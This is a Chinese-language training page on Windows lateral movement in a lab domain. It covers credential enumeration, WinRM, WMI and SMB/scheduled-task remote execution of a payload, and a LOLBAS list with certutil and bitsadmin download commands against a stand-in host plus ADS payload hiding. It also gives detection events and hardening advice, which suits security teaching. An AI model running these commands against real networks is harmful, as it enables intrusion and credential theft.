Windows 横向移动
========================================

本节导学
----------------------------------------
学完这一节，你能从一台已拿下的 Windows 主机出发，按"清点凭据 → 确认可达 → 选执行方式 → 复用新凭据"的顺序扩展到域内其它主机。前置是 Windows 认证（``auth/windows``、``auth/ntlm``）与域基础（``domain/domain``）。

原理
----------------------------------------
横向移动的本质是"用 A 机器上拿到的凭据，去 B 机器上认证"。Windows 的认证协议（NTLM/Kerberos）允许把凭据以散列或票据的形式复用，而远程管理服务（SMB、WMI、WinRM、RDP、MSSQL）都接受这类认证。类比一下：你捡到一张门禁卡，只要能走到别的楼的门禁前，卡就还能刷。

因果链：拿到凭据 → 找到开放的管理接口 → 用凭据发起认证 → 在目标上执行 → 从目标再取凭据 → 重复。

分类与判断
----------------------------------------
按认证材料分：明文口令、NTLM 散列、Kerberos 票据、证书、令牌。判据是"目标接受哪种材料"。
按执行通道分：SMB 与计划任务、WMI、WinRM、PsExec 类、RDP、MSSQL 的 ``xp_cmdshell``。判据是"哪个端口开着且账号有权限"。
按前提分：同口令复用、本地管理员口令相同、域管登录留下的凭据。判据是"这些账号是否在多台主机上有管理员权限"。

前置知识速查
----------------------------------------
先确认身份与可达性：

::

    whoami /all                 # 当前用户、组、特权
    net view /domain            # 域内主机（需域环境）
    nltest /dsgetdc:DOMAIN      # 定位域控
    Test-NetConnection TARGET -Port 445

常见通道与端口：SMB 445、WMI 135+动态端口、WinRM 5985/5986、RDP 3389、MSSQL 1433。

环境准备
----------------------------------------
自建实验域最稳妥：一台域控 + 两台成员机 + 一台 CA，全部用快照。或用现成的 AD 实验环境（GOAD 一类），注意与生产隔离。

::

    # 允许凭据通过网络认证（仅实验域）
    # 组策略或注册表：LocalAccountTokenFilterPolicy = 1
    # 打开 WinRM（实验机）
    Enable-PSRemoting -Force

分步实操
----------------------------------------
Step 1 清点凭据。看当前会话里有什么可用：

::

    cmdkey /list
    dir C:\Users\%USERNAME%\AppData\Local\Microsoft\Credentials 2>nul
    # 域内可用 Kerberos 票据查看
    klist

应看到：有保存的凭据或有效票据，说明可以直接复用，不必再破解。

Step 2 找可达目标。先看本机连接与 ARP，再扫管理端口：

::

    netstat -ano | findstr ESTABLISHED
    arp -a
    nmap -Pn -p 445,135,5985,3389,1433 TARGET

应看到：445 开放且账号有管理员权限，是优先路线。

Step 3 选通道执行。以 WinRM 为例（凭据可用明文或散列配合工具）：

::

    # 合法管理工具
    Enter-PSSession -ComputerName TARGET -Credential DOMAIN\USER
    Invoke-Command -ComputerName TARGET -ScriptBlock { whoami }

    # 命令行侧
    winrs -r:TARGET -u:DOMAIN\USER -p:PASSWORD "whoami"

应看到：返回目标主机上的用户名，说明执行成功。

Step 4 SMB 路线。有管理员凭据时可用计划任务或服务方式：

::

    net use \\TARGET\C$ /user:DOMAIN\USER PASSWORD
    copy payload.exe \\TARGET\C$\Windows\Temp\
    schtasks /create /s TARGET /tn TASK_NAME /tr "C:\Windows\Temp\payload.exe" /sc once /st 23:59
    schtasks /run /s TARGET /tn TASK_NAME

应看到：任务创建成功，随后进程在目标上出现（可在目标侧用 ``tasklist`` 验证）。

Step 5 WMI 路线。不落地文件、只走 DCOM：

::

    wmic /node:TARGET /user:DOMAIN\USER /password:PASSWORD process call create "cmd /c whoami > C:\Windows\Temp\out.txt"

应看到：目标 ``C:\Windows\Temp\out.txt`` 内容为执行结果。

Step 6 复用新凭据。进入目标后重复 Step 1，继续扩展。注意域内高价值目标（域控、CA、备份服务器）优先级最高。

验证与判读
----------------------------------------
- 判断"真的进去了"：目标侧能看到对应进程或文件，且账号与预期一致
- 判断"权限层级"：``whoami /groups`` 里是否出现管理员组
- 判断"是否留痕"：目标侧 4624 登录类型 3/10、4697/7045 服务创建、计划任务事件都会记录
- 失败时先查三件事：账号在目标上是否有权限、目标是否开了对应服务、网络策略是否放行

LOLBAS 与白利用
----------------------------------------
LOLBAS 全称 Living Off The Land Binaries and Scripts（and also Libraries），由 Christopher Campbell、Matt Graeber 在 DerbyCon 2013 提出概念，后由 Philip Goh 命名。这些程序通常有微软或第三方签名，除正常功能外还能被用于下载、执行、绕过 UAC 与应用控制。

常见程序与用途（保留原有清单）：

- ``appsyncvpublishing.exe``：执行 powershell
- ``bitsadmin.exe``：下载 / 复制 / 代码执行
    - 下载：``bitsadmin /transfer JOB_NAME /priority HIGH https://example.com/a.exe C:\path\a.exe``
    - 组合：``bitsadmin /create 1``、``/addfile 1 SRC DST``、``/SetNotifyCmdLine 1 C:\path\cmd.exe NULL``、``/RESUME 1``
- ``cdb.exe``：调试器，可加载脚本
- ``certutil.exe``：证书管理与编解码
    - 下载：``certutil -urlcache -split -f https://example.com/a.exe``\ （有缓存，需显式删除）
    - 编解码：``certutil -encode`` / ``certutil -decode``
- ``cmd.exe``、``control.exe``\ （加载 dll）、``csc.exe``\ （编译 C# 载荷）、``cscript.exe`` / ``wscript.exe``\ （脚本宿主）
- ``expand.exe``\ （解压）、``forfiles.exe``\ （``forfiles /p C:\Windows\System32 /m notepad.exe /c calc.exe``）
- ``mofcomp.exe``\ （编译 mof，配合 WMI 订阅持久化）、``makecab.exe``
- ``msbuild.exe``\ （构建项目即执行代码）、``mshta.exe``\ （执行 HTA）、``msiexec.exe``\ （安装 msi / 加载 dll）、``msxsl.exe``\ （XSL 脚本）
- ``netsh.exe``\ （防火墙与代理配置）、``installutil.exe``\ （.NET 安装器执行）、``IEExec.exe``
- ``powershell.exe``、``psexec.exe``、``reg.exe`` / ``regedit.exe``、``regsvr32.exe``\ （Squiblydoo）、``rundll32.exe``
- ``sc.exe``\ （服务控制）、``schtasks.exe``\ （计划任务）、``shred``\ （覆写文件）
- ``type.exe``\ （配合 ADS 隐藏：``type payload.exe > target.txt:hidden``）
- ``wmic.exe``、``windbg.exe``、``winrm.exe``\ （``winrm invoke Create``）、``waitfor.exe``\ （信号同步）

判读要点：这些程序本身合法，检测看的是"参数组合是否异常"——例如 ``certutil`` 带 ``-urlcache`` 且目标为外网、``mshta`` 直接接 URL、``regsvr32`` 带 ``/i:http``。

常见坑
----------------------------------------
- 用域管账号直接登录普通主机，凭据落在低安全级别机器上（Tier 模型要遵守）
- 只测 SMB，忽略 WinRM 与 WMI，实际环境里后者常可用
- 拿到散列后直接用明文工具，忽略需要 ``PtH`` 支持的工具差异
- 计划任务用错时区或权限，任务创建成功但不执行
- 大量并发扫描与登录，触发账号锁定与告警

练习
----------------------------------------
1. 在实验域里用同一口令在两台成员机上复现"同口令复用"，并说明如何用 LAPS 阻断
2. 分别用 WinRM、WMI、计划任务在目标执行 ``whoami``，比较三者在目标侧留下的日志差异
3. 用 ``certutil`` 在实验机下载一个自建 HTTP 服务上的文件，并写出对应的检测规则思路
4. 给出一份"域内横向最小权限"的整改清单（至少 5 条）

小结
----------------------------------------
横向移动 = 凭据 + 通道 + 权限。先把凭据管住（LAPS、分层管理、禁用 NTLM），比堆检测规则更有效。

参考链接
----------------------------------------
- `MITRE ATT&CK Lateral Movement <https://attack.mitre.org/tactics/TA0008/>`_
- `LOLBAS <https://lolbas-project.github.io/>`_
- `Impacket <https://github.com/fortra/impacket>`_
- `Microsoft Learn: Windows 安全基线 <https://learn.microsoft.com/windows/security/>`_